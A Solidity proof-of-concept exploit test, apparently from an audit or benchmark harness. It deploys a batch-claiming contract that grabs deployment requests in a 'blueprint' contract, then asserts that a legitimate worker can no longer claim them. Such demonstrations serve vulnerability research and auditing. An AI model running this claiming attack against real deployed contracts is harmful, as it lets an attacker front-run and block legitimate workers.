// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface ISubmitDeployment_108_L08_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract BatchClaimer_108_L08_r1 {
    function claim(address bp, bytes32[] calldata pids, bytes32[] calldata rids) external {
        for (uint256 i = 0; i < pids.length; i++) {
            ISubmitDeployment_108_L08_r1(bp).submitDeploymentRequest(pids[i], rids[i]);
        }
    }
}

contract Exploit_108_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pA = bytes32(uint256(1));
        bytes32 pB = bytes32(uint256(2));
        bytes32 pC = bytes32(uint256(3));

        bytes32 rA = blueprint.createProjectIDAndDeploymentRequest(pA, "proposalA", "https://server");
        bytes32 rB = blueprint.createProjectIDAndDeploymentRequest(pB, "proposalB", "https://server");
        bytes32 rC = blueprint.createProjectIDAndDeploymentRequest(pC, "proposalC", "https://server");

        address legitWorker = address(0xBEEF);

        // Probe before: legitimate worker claims request A successfully.
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pA, rA)
        );
        assertTrue(okBefore, "legit claim before should succeed");

        // Attacker contract atomically claims requests B and C in one transaction.
        BatchClaimer_108_L08_r1 attacker = new BatchClaimer_108_L08_r1();
        address attackerAddr = address(attacker);
        _attacker(attackerAddr);

        bytes32[] memory pids = new bytes32[](2);
        bytes32[] memory rids = new bytes32[](2);
        pids[0] = pB;
        rids[0] = rB;
        pids[1] = pC;
        rids[1] = rC;
        attacker.claim(address(blueprint), pids, rids);

        // Probe after: legitimate worker cannot claim fresh request B anymore.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pB, rB)
        );
        assertFalse(okAfter, "legit claim after should revert due to attacker batch claim");
    }
}
